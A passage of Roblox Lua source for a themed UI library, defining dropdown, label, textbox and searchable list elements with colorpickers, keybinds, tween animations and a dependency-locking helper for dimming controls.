                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(110, 97, 161)
                    })  OptionItems["Accent2"]:AddToTheme({BackgroundColor3 = "Dark Accent"})

                    OptionItems["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        FontFace = Library.MenuFont,
                        TextColor3 = Library.Theme["Text"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        Text = Option,
                        AnchorPoint = Vector2New(0, 0.5),
                        Size = UDim2New(0, 0, 0, 15),
                        BackgroundTransparency = 1,
                        Position = UDim2New(0, 10, 0.5, -2),
                        BorderSizePixel = 0,
                        AutomaticSize = Enum.AutomaticSize.X,
                        TextSize = 12,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })  OptionItems["Text"]:AddToTheme({TextColor3 = function()
                        return Library.Theme["Text"]
                    end})

                    OptionItems["Background"] = Instances:Create("Frame", {
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        BorderColor3 = FromRGB(0, 0, 0),
                        Size = UDim2New(1, 0, 1, 0),
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })

                    Instances:Create("UIGradient", {
                        Parent = OptionItems["Background"].Instance,
                        Name = "\0",
                        Transparency = NumSequence{NumSequenceKeypoint(0, 0.956250011920929), NumSequenceKeypoint(0.06, 0.9750000238418579), NumSequenceKeypoint(0.739, 1), NumSequenceKeypoint(1, 1)}
                    })
                end

                local OptionData = {
                    Button = OptionItems["Disabled"],
                    Accent1 = OptionItems["Accent1"],
                    Accent2 = OptionItems["Accent2"],
                    Text = OptionItems["Text"],
                    Background = OptionItems["Background"],
                    Name = Option,
                    Selected = false
                }

                function OptionData:Toggle(Status)
                    if Status == "Active" then
                        OptionData.Accent1:Tween(nil, {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                        OptionData.Accent2:Tween(nil, {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                        OptionData.Text:ChangeItemTheme({TextColor3 = "Accent"})
                        OptionData.Text:Tween(nil, {TextColor3 = Library.Theme.Accent})
                        OptionData.Background:Tween(nil, {BackgroundTransparency = 0})
                    else
                        OptionData.Accent1:Tween(nil, {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                        OptionData.Accent2:Tween(nil, {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                        OptionData.Text:ChangeItemTheme({TextColor3 = function()
                            return Library.Theme["Text"]
                        end})
                        OptionData.Text:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                        OptionData.Background:Tween(nil, {BackgroundTransparency = 1})
                    end
                end

                function OptionData:OnHover()
                    if OptionData.Selected then return end
                    OptionData.Text:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                end

                function OptionData:OnHoverLeave()
                    if OptionData.Selected then return end
                    OptionData.Text:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                end

                OptionData.Button:OnHover(OptionData.OnHover)
                OptionData.Button:OnHoverLeave(OptionData.OnHoverLeave)

                function OptionData:Set()
                    OptionData.Selected = not OptionData.Selected

                    if Dropdown.Multi then
                        local Index = TableFind(Dropdown.Value, OptionData.Name)

                        if Index then
                            TableRemove(Dropdown.Value, Index)
                        else
                            TableInsert(Dropdown.Value, OptionData.Name)
                        end

                        OptionData:Toggle(Index and "Inactive" or "Active")

                        Library.Flags[Dropdown.Flag] = Dropdown.Value

                        local TextFormat = #Dropdown.Value > 0 and TableConcat(Dropdown.Value, ", ") or "--"
                        Items["Value"].Instance.Text = TextFormat
                    else
                        if OptionData.Selected then
                            Dropdown.Value = OptionData.Name
                            Library.Flags[Dropdown.Flag] = OptionData.Name

                            OptionData.Selected = true
                            OptionData:Toggle("Active")

                            for Index, Value in Dropdown.Options do
                                if Value ~= OptionData then
                                    Value.Selected = false
                                    Value:Toggle("Inactive")
                                end
                            end

                            Items["Value"].Instance.Text = OptionData.Name
                        else
                            Dropdown.Value = nil
                            Library.Flags[Dropdown.Flag] = nil

                            OptionData.Selected = false
                            OptionData:Toggle("Inactive")

                            Items["Value"].Instance.Text = "--"
                        end
                    end

                    if Dropdown.Callback then
                        Library:SafeCall(Dropdown.Callback, Dropdown.Value)
                    end
                end

                OptionData.Button:Connect("MouseButton1Down", function()
                    OptionData:Set()
                end)

                Dropdown.Options[OptionData.Name] = OptionData
                return OptionData
            end

            function Dropdown:Set(Option)
                if Dropdown.Multi then
                    if type(Option) ~= "table" then
                        return
                    end

                    Dropdown.Value = Option
                    Library.Flags[Dropdown.Flag] = Option

                    for Index, Value in Option do
                        local OptionData = Dropdown.Options[Value]

                        if not OptionData then
                            continue
                        end

                        OptionData.Selected = true
                        OptionData:Toggle("Active")
                    end

                    Items["Value"].Instance.Text = #Option > 0 and TableConcat(Option, ", ") or "--"
                else
                    if not Dropdown.Options[Option] then
                        return
                    end

                    local OptionData = Dropdown.Options[Option]

                    Dropdown.Value = Option
                    Library.Flags[Dropdown.Flag] = Option

                    for Index, Value in Dropdown.Options do
                        if Value ~= OptionData then
                            Value.Selected = false
                            Value:Toggle("Inactive")
                        else
                            Value.Selected = true
                            Value:Toggle("Active")
                        end
                    end

                    Items["Value"].Instance.Text = Option
                end

                if Dropdown.Callback then
                    Library:SafeCall(Dropdown.Callback, Dropdown.Value)
                end
            end

            function Dropdown:Remove(Option)
                if not Dropdown.Options[Option] then
                    return
                end

                Dropdown.Options[Option].Button:Clean()
                Dropdown.Options[Option] = nil
            end

            function Dropdown:Refresh(List)
                for Index, Value in Dropdown.Options do
                    Dropdown:Remove(Value.Name)
                end

                for Index, Value in List do
                    Dropdown:Add(Value)
                end
            end

            local CompareVectors = function(PointA, PointB)
                return (PointA.X < PointB.X) or (PointA.Y < PointB.Y)
            end

            local IsClipped = function(Object, Column)
                local Parent = Column

                local BoundryTop = Parent.AbsolutePosition
                local BoundryBottom = BoundryTop + Parent.AbsoluteSize

                local Top = Object.AbsolutePosition
                local Bottom = Top + Object.AbsoluteSize

                return CompareVectors(Top, BoundryTop) or CompareVectors(BoundryBottom, Bottom)
            end

            Items["Indicator"]:Connect("Changed", function(Property)
                if Property == "AbsolutePosition" and Dropdown.IsOpen then
                    Dropdown.IsOpen = not IsClipped(Items["DropdownHolder"].Instance, Dropdown.Section.Items["Outline"].Instance.Parent)
                    Items["DropdownHolder"].Instance.Visible = Dropdown.IsOpen
                end
            end)

            Items["Indicator"]:Connect("MouseButton1Down", function()
                Dropdown:SetOpen(not Dropdown.IsOpen)
            end)

            Library:Connect(UserInputService.InputBegan, function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    if not Dropdown.IsOpen then
                        return
                    end

                    if Library:IsMouseOverFrame(Items["DropdownHolder"]) then
                        return
                    end

                    Dropdown:SetOpen(false)
                end
            end)

            for Index, Value in Dropdown.Items do
                Dropdown:Add(Value)
            end

            if Dropdown.Default then
                Dropdown:Set(Dropdown.Default)
            end

            Library.SetFlags[Dropdown.Flag] = function(Value)
                Dropdown:Set(Value)
            end

            Dropdown.UI = Items
            return Dropdown
        end

        Library.Sections.Label = function(self, Text, LabelData)
            local Label = {
                Window = self.Window,
                Page = self.Page,
                Section = self,

                Name = Text or "Label"
            }

            local Items = { } do
                Items["Label"] = Instances:Create("Frame", {
                    Parent = Label.Section.Items["ElementsHolder"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 15),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Label"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Label.Name,
                    Size = UDim2New(0, 0, 0, 13),
                    Position = UDim2New(0, 17, 0, -2),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Label"].Instance:SetAttribute("IsLabel", true)

                Items["EXAMPLAR_"] = Instances:Create("Frame", {
                    Parent = Items["Label"].Instance,
                    Name = "\0",
                    Position = UDim2New(1, -8, 0, -1),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0, 0, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["EXAMPLAR_"].Instance,
                    Name = "\0",
                    VerticalAlignment = Enum.VerticalAlignment.Center,
                    FillDirection = Enum.FillDirection.Horizontal,
                    HorizontalAlignment = Enum.HorizontalAlignment.Right,
                    Padding = UDimNew(0, 5),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })
            end

            do
                local Accessories = Items["EXAMPLAR_"].Instance:FindFirstChildOfClass("UIListLayout")
                local Update = FitText(Items["Text"], Items["Label"].Instance, 17, function()
                    return Accessories.AbsoluteContentSize.X + 14
                end)

                Library:Connect(Accessories:GetPropertyChangedSignal("AbsoluteContentSize"), Update)
            end

            function Label:SetText(Text)
                Text = tostring(Text)
                Items["Text"].Instance.Text = Text
            end

            function Label:SetVisibility(Bool)
                Items["Label"].Instance.Visible = Bool
            end

            function Label:Colorpicker(Data)
                Data = Data or { }

                local Colorpicker = {
                    Window = Label.Section.Window,
                    Page = Label.Section.Page,
                    Section = Label.Section,

                    Flag = Data.Flag or Data.flag or Library:NextFlag(),
                    Default = Data.Default or Data.default or Color3.fromRGB(255, 255, 255),
                    Alpha = Data.Alpha or Data.alpha or 0,
                    Callback = Data.Callback or Data.callback or function() end
                }

                local NewColorpicker, ColorpickerItems = Library:CreateColorpicker({
                    Parent = Items["EXAMPLAR_"],
                    Page = Colorpicker.Page,
                    Flag = Colorpicker.Flag,
                    Section = Colorpicker.Section,
                    Default = Colorpicker.Default,
                    Alpha = Colorpicker.Alpha,
                    Callback = Colorpicker.Callback,
                })

                return NewColorpicker
            end

            function Label:Keybind(Data)
                Data = Data or { }

                local Keybind = {
                    Window = Label.Window,
                    Page = Label.Page,
                    Section = Label.Section,

                    Name = Data.Name or Data.name or Label.Name,
                    Flag = Data.Flag or Data.flag or Library:NextFlag(),
                    Default = Data.Default or Data.default or Enum.KeyCode.RightShift,
                    Callback = Data.Callback or Data.callback or function() end,
                    Mode = Data.Mode or Data.mode or "Toggle",
                }

                local NewKeybind = Library:CreateKeybind({
                    Name = Keybind.Name,
                    Parent = Items["EXAMPLAR_"],
                    Flag = Keybind.Flag,
                    Section = Keybind.Section,
                    Default = Keybind.Default,
                    Mode = Keybind.Mode,
                    Callback = Keybind.Callback
                })

                return NewKeybind
            end

            if type(LabelData) == "table" then
                if LabelData.TextSize then
                    Items["Text"].Instance.TextSize = LabelData.TextSize
                end
                if LabelData.Theme then
                    Items["Text"]:ChangeItemTheme({TextColor3 = LabelData.Theme})
                    Items["Text"].Instance.TextColor3 = Library.Theme[LabelData.Theme]
                end
            end
            Label.UI = Items

            return Label
        end

        Library.Sections.Textbox = function(self, Data)
            Data = Data or { }

            local Textbox = {
                Window = self.Window,
                Page = self.Page,
                Section = self,

                Name = Data.Name or Data.name,
                Flag = Data.Flag or Data.flag or Library:NextFlag(),
                Default = Data.Default or Data.default or "",
                Callback = Data.Callback or Data.callback or function() end,
                Placeholder = Data.Placeholder or Data.placeholder or "Placeholder",
                Numeric = Data.Numeric or Data.numeric or false,
                Finished = Data.Finished or Data.finished or false,
                Multiline = Data.Multiline or Data.multiline or false,
                Height = Data.Height or Data.height or 150,

                Value = ""
            }

            local AfterLabel = false do
                local Last
                for _, Child in Textbox.Section.Items["ElementsHolder"].Instance:GetChildren() do
                    if Child:IsA("GuiObject") then
                        Last = Child
                    end
                end
                AfterLabel = Last ~= nil and Last:GetAttribute("IsLabel") == true
            end

            local Items = { } do
                Items["Textbox"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Element"},
                    Parent = Textbox.Section.Items["ElementsHolder"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 1, 0, 1),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, Textbox.Name and 38 or (AfterLabel and 10 or 20)),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Element"]
                })

                Items["Input"] = Instances:Create("TextBox", {
                    Theme = {TextColor3 = "Text", PlaceholderColor3 = "Inactive Text", BackgroundColor3 = "Element"},
                    Parent = Items["Textbox"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    ClipsDescendants = true,
                    Size = UDim2New(1, -25, 0, Textbox.Name and 21 or 20),
                    Position = UDim2New(0, 17, 0, Textbox.Name and 17 or (AfterLabel and -20 or 0)),
                    BorderSizePixel = 2,
                    PlaceholderColor3 = Library.Theme["Inactive Text"],
                    CursorPosition = -1,
                    PlaceholderText = Textbox.Placeholder,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextSize = 12,
                    BackgroundColor3 = Library.Theme["Element"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Input"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Input"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Input"].Instance,
                    Name = "\0",
                    PaddingLeft = UDimNew(0, 8)
                })

                if Textbox.Name then
                    Items["Text"] = Instances:Create("TextLabel", {
                        Theme = {TextColor3 = "Text"},
                        Parent = Items["Textbox"].Instance,
                        Name = "\0",
                        FontFace = Library.MenuFont,
                        TextColor3 = Library.Theme["Text"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        Text = Textbox.Name,
                        Size = UDim2New(0, 0, 0, 13),
                        Position = UDim2New(0, 17, 0, -2),
                        BackgroundTransparency = 1,
                        TextXAlignment = Enum.TextXAlignment.Left,
                        BorderSizePixel = 0,
                        AutomaticSize = Enum.AutomaticSize.X,
                        TextSize = 12,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })
                end
            end

            if Textbox.Multiline then
                local Top = Textbox.Name and 17 or 0
                Items["Textbox"].Instance.Size = UDim2New(1, 0, 0, Textbox.Height + Top)
                local Input = Items["Input"].Instance
                Input.Size = UDim2New(1, -25, 1, -Top)
                Input.Position = UDim2New(0, 17, 0, Top)
                Input.MultiLine = true
                Input.TextWrapped = true
                Input.ClearTextOnFocus = false
                Input.TextYAlignment = Enum.TextYAlignment.Top
                Input.TextXAlignment = Enum.TextXAlignment.Left
                local Pad = Input:FindFirstChildOfClass("UIPadding")
                if Pad then
                    Pad.PaddingTop = UDimNew(0, 4)
                    Pad.PaddingRight = UDimNew(0, 4)
                end
            end

            function Textbox:Get()
                return Textbox.Value
            end

            function Textbox:SetVisibility(Bool)
                Items["Textbox"].Instance.Visible = Bool
            end

            function Textbox:Set(Value)
                if Textbox.Numeric then
                    if (not tonumber(Value)) and StringLen(tostring(Value)) > 0 then
                        Value = Textbox.Value
                    end
                end

                Textbox.Value = Value
                Items["Input"].Instance.Text = Value
                Library.Flags[Textbox.Flag] = Value

                if Textbox.Callback then
                    Library:SafeCall(Textbox.Callback, Value)
                end
            end

            if Textbox.Finished then
                Items["Input"]:Connect("FocusLost", function(PressedEnterQuestionMark)
                    if PressedEnterQuestionMark then
                        Textbox:Set(Items["Input"].Instance.Text)
                    end
                end)
            else
                Items["Input"].Instance:GetPropertyChangedSignal("Text"):Connect(function()
                    Textbox:Set(Items["Input"].Instance.Text)
                end)
            end

            if Textbox.Default then
                Textbox:Set(Textbox.Default)
            end

            Library.SetFlags[Textbox.Flag] = function(Value)
                Textbox:Set(Value)
            end

            return Textbox
        end

        Library.Sections.Searchbox = function(self, Data)
            Data = Data or { }

            local Dropdown = {
                Window = self.Window,
                Page = self.Page,
                Section = self,

                Name = Data.Name or Data.name or "Dropdown",
                Flag = Data.Flag or Data.flag or Library:NextFlag(),
                Default = Data.Default or Data.default or "",
                Multi = Data.Multi or Data.multi or false,
                Items = Data.Items or Data.items or { },
                Callback = Data.Callback or Data.callback or function() end,

                Options = { },
                Value = { },
                IsOpen = false
            }

            local Items = { } do
                Items["List"] = Instances:Create("Frame", {
                    Parent = Dropdown.Section.Items["ElementsHolder"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 200),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["List"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Dropdown.Name,
                    Size = UDim2New(0, 0, 0, 13),
                    Position = UDim2New(0, 17, 0, -2),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["ListBackground"] = Instances:Create("Frame", {
                    Parent = Items["List"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, 17, 0, 22),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -25, 1, -22),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(0, 0, 0)
                })

                Items["Search"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Element"},
                    Parent = Items["ListBackground"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, 1, 0, 1),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -2, 0, 20),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Element"]
                })

                Items["Input"] = Instances:Create("TextBox", {
                    Theme = {TextColor3 = "Text", PlaceholderColor3 = "Inactive Text"},
                    Parent = Items["Search"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    Size = UDim2New(1, -16, 1, 0),
                    Position = UDim2New(0, 8, 0, 0),
                    ClipsDescendants = true,
                    BorderSizePixel = 0,
                    BackgroundTransparency = 1,
                    PlaceholderColor3 = Library.Theme["Inactive Text"],
                    CursorPosition = -1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["ListInline"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Element"},
                    Parent = Items["ListBackground"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, 2, 0, 22),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -4, 1, -24),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Element"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["ListInline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["ListInline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Items["OptionHolder"] = Instances:Create("ScrollingFrame", {
                    Parent = Items["ListInline"].Instance,
                    Name = "\0",
                    ScrollBarImageColor3 = FromRGB(0, 0, 0),
                    Active = true,
                    AutomaticCanvasSize = Enum.AutomaticSize.Y,
                    ScrollBarThickness = 0,
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, 0, 1, 0),
                    BackgroundColor3 = FromRGB(255, 255, 255),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    CanvasSize = UDim2New(0, 0, 0, 0)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["OptionHolder"].Instance,
                    Name = "\0",
                    SortOrder = Enum.SortOrder.LayoutOrder
                })
            end

            function Dropdown:SetVisibility(Bool)
                Items["List"].Instance.Visible = Bool
            end

            function Dropdown:Add(Option)
                local OptionItems = { } do
                    OptionItems["Disabled"] = Instances:Create("TextButton", {
                        Parent = Items["OptionHolder"].Instance,
                        Name = "\0",
                        Text = "",
                        AutoButtonColor = false,
                        FontFace = Library.MenuFont,
                        TextColor3 = FromRGB(0, 0, 0),
                        TextTransparency = 1,
                        Size = UDim2New(1, 0, 0, 25),
                        Selectable = true,
                        BackgroundTransparency = 1,
                        BorderSizePixel = 0,
                        BorderColor3 = FromRGB(0, 0, 0),
                        Active = true,
                        TextSize = 12,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })

                    OptionItems["Accent1"] = Instances:Create("Frame", {
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        BackgroundTransparency = 1,
                        Size = UDim2New(0, 1, 0, 0),
                        BorderColor3 = FromRGB(0, 0, 0),
                        AnchorPoint = Vector2New(0, 0.5),
                        Position = UDim2New(0, 0, 0.5, 0),
                        ZIndex = 1,
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(166, 147, 243)
                    })  OptionItems["Accent1"]:AddToTheme({BackgroundColor3 = "Accent"})

                    OptionItems["Accent2"] = Instances:Create("Frame", {
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        BorderColor3 = FromRGB(0, 0, 0),
                        BackgroundTransparency = 1,
                        Position = UDim2New(0, 1, 0.5, 0),
                        AnchorPoint = Vector2New(0, 0.5),
                        ZIndex = 1,
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(110, 97, 161)
                    })  OptionItems["Accent2"]:AddToTheme({BackgroundColor3 = "Dark Accent"})

                    OptionItems["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        FontFace = Library.MenuFont,
                        TextColor3 = Library.Theme["Text"],
                        BorderColor3 = FromRGB(0, 0, 0),
                        Text = Option,
                        AnchorPoint = Vector2New(0, 0.5),
                        Size = UDim2New(0, 0, 0, 15),
                        BackgroundTransparency = 1,
                        Position = UDim2New(0, 10, 0.5, -2),
                        BorderSizePixel = 0,
                        AutomaticSize = Enum.AutomaticSize.X,
                        TextSize = 12,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })  OptionItems["Text"]:AddToTheme({TextColor3 = function()
                        return Library.Theme["Text"]
                    end})

                    OptionItems["Background"] = Instances:Create("Frame", {
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        BorderColor3 = FromRGB(0, 0, 0),
                        Size = UDim2New(1, 0, 1, 0),
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })

                    Instances:Create("UIGradient", {
                        Parent = OptionItems["Background"].Instance,
                        Name = "\0",
                        Transparency = NumSequence{NumSequenceKeypoint(0, 0.956250011920929), NumSequenceKeypoint(0.06, 0.9750000238418579), NumSequenceKeypoint(0.739, 1), NumSequenceKeypoint(1, 1)}
                    })
                end

                local OptionData = {
                    Button = OptionItems["Disabled"],
                    Accent1 = OptionItems["Accent1"],
                    Accent2 = OptionItems["Accent2"],
                    Text = OptionItems["Text"],
                    Background = OptionItems["Background"],
                    Name = Option,
                    Selected = false
                }

                function OptionData:Toggle(Status)
                    if Status == "Active" then
                        OptionData.Accent1:Tween(nil, {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                        OptionData.Accent2:Tween(nil, {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                        OptionData.Text:ChangeItemTheme({TextColor3 = "Accent"})
                        OptionData.Text:Tween(nil, {TextColor3 = Library.Theme.Accent})
                        OptionData.Background:Tween(nil, {BackgroundTransparency = 0})
                    else
                        OptionData.Accent1:Tween(nil, {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                        OptionData.Accent2:Tween(nil, {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                        OptionData.Text:ChangeItemTheme({TextColor3 = function()
                            return Library.Theme["Text"]
                        end})
                        OptionData.Text:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                        OptionData.Background:Tween(nil, {BackgroundTransparency = 1})
                    end
                end

                function OptionData:OnHover()
                    if OptionData.Selected then return end
                    OptionData.Text:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                end

                function OptionData:OnHoverLeave()
                    if OptionData.Selected then return end
                    OptionData.Text:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                end

                OptionData.Button:OnHover(OptionData.OnHover)
                OptionData.Button:OnHoverLeave(OptionData.OnHoverLeave)

                function OptionData:Set()
                    OptionData.Selected = not OptionData.Selected

                    if Dropdown.Multi then
                        local Index = TableFind(Dropdown.Value, OptionData.Name)

                        if Index then
                            TableRemove(Dropdown.Value, Index)
                        else
                            TableInsert(Dropdown.Value, OptionData.Name)
                        end

                        OptionData:Toggle(Index and "Inactive" or "Active")

                        Library.Flags[Dropdown.Flag] = Dropdown.Value
                    else
                        if OptionData.Selected then
                            Dropdown.Value = OptionData.Name
                            Library.Flags[Dropdown.Flag] = OptionData.Name

                            OptionData.Selected = true
                            OptionData:Toggle("Active")

                            for Index, Value in Dropdown.Options do
                                if Value ~= OptionData then
                                    Value.Selected = false
                                    Value:Toggle("Inactive")
                                end
                            end
                        else
                            Dropdown.Value = nil
                            Library.Flags[Dropdown.Flag] = nil

                            OptionData.Selected = false
                            OptionData:Toggle("Inactive")
                        end
                    end

                    if Dropdown.Callback then
                        Library:SafeCall(Dropdown.Callback, Dropdown.Value)
                    end
                end

                OptionData.Button:Connect("MouseButton1Down", function()
                    OptionData:Set()
                end)

                Dropdown.Options[OptionData.Name] = OptionData
                return OptionData
            end

            function Dropdown:Set(Option)
                if Dropdown.Multi then
                    if type(Option) ~= "table" then
                        return
                    end

                    Dropdown.Value = Option
                    Library.Flags[Dropdown.Flag] = Option

                    for Index, Value in Option do
                        local OptionData = Dropdown.Options[Value]

                        if not OptionData then
                            continue
                        end

                        OptionData.Selected = true
                        OptionData:Toggle("Active")
                    end
                else
                    if not Dropdown.Options[Option] then
                        return
                    end

                    local OptionData = Dropdown.Options[Option]

                    Dropdown.Value = Option
                    Library.Flags[Dropdown.Flag] = Option

                    for Index, Value in Dropdown.Options do
                        if Value ~= OptionData then
                            Value.Selected = false
                            Value:Toggle("Inactive")
                        else
                            Value.Selected = true
                            Value:Toggle("Active")
                        end
                    end
                end

                if Dropdown.Callback then
                    Library:SafeCall(Dropdown.Callback, Dropdown.Value)
                end
            end

            function Dropdown:Remove(Option)
                if not Dropdown.Options[Option] then
                    return
                end

                Dropdown.Options[Option].Button:Clean()
                Dropdown.Options[Option] = nil
            end

            function Dropdown:Refresh(List)
                for Index, Value in Dropdown.Options do
                    Dropdown:Remove(Value.Name)
                end

                for Index, Value in List do
                    Dropdown:Add(Value)
                end
            end

            local SearchStepped

            Items["Input"]:Connect("Focused", function()
                SearchStepped = RunService.RenderStepped:Connect(function()
                    for Index, Value in Dropdown.Options do
                        if StringFind(StringLower(Value.Name), StringLower(Items["Input"].Instance.Text)) then
                            Value.Button.Instance.Visible = true
                        else
                            Value.Button.Instance.Visible = false
                        end
                    end
                end)
            end)

            Items["Input"]:Connect("FocusLost", function()
                SearchStepped:Disconnect()
            end)

            for Index, Value in Dropdown.Items do
                Dropdown:Add(Value)
            end

            if Dropdown.Default then
                Dropdown:Set(Dropdown.Default)
            end

            Library.SetFlags[Dropdown.Flag] = function(Value)
                Dropdown:Set(Value)
            end

            return Dropdown
        end

        do
            local LOCK_Z = 60
            local LOCK_TRANSPARENCY = 1

            local Refresh

            local DimText = function(State, Locked)
                local Skip = { }
                for _, Overlay in State.Overlays do
                    Skip[Overlay.Instance] = true
                end

                local Info = TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
                local DimTextColor = Library.Theme["Inactive Text"]:Lerp(Library.Theme["Background"], 0.25)

                for _, Root in State.Roots do
                    local List = Root:GetDescendants()
                    TableInsert(List, Root)

                    for _, Object in List do
                        if Skip[Object] then
                            continue
                        end

                        if Locked then
                            local Saved = State.Saved[Object]
                            if Saved == nil then
                                Saved = { }
                                State.Saved[Object] = Saved
                            end

                            local Goal = { }

                            if next(Goal) then
                                TweenService:Create(Object, Info, Goal):Play()
                            end
                        else
                            local Saved = State.Saved[Object]
                            if Saved ~= nil then
                                State.Saved[Object] = nil
                                if next(Saved) then
                                    TweenService:Create(Object, Info, Saved):Play()
                                end
                            end
                        end
                    end
                end
            end

            local IsActive = function(Parent)
                local State = Parent.DependencyState
                if State and State.Locked then
                    return false
                end
                return Parent.Value == true
            end

            local DependsOn
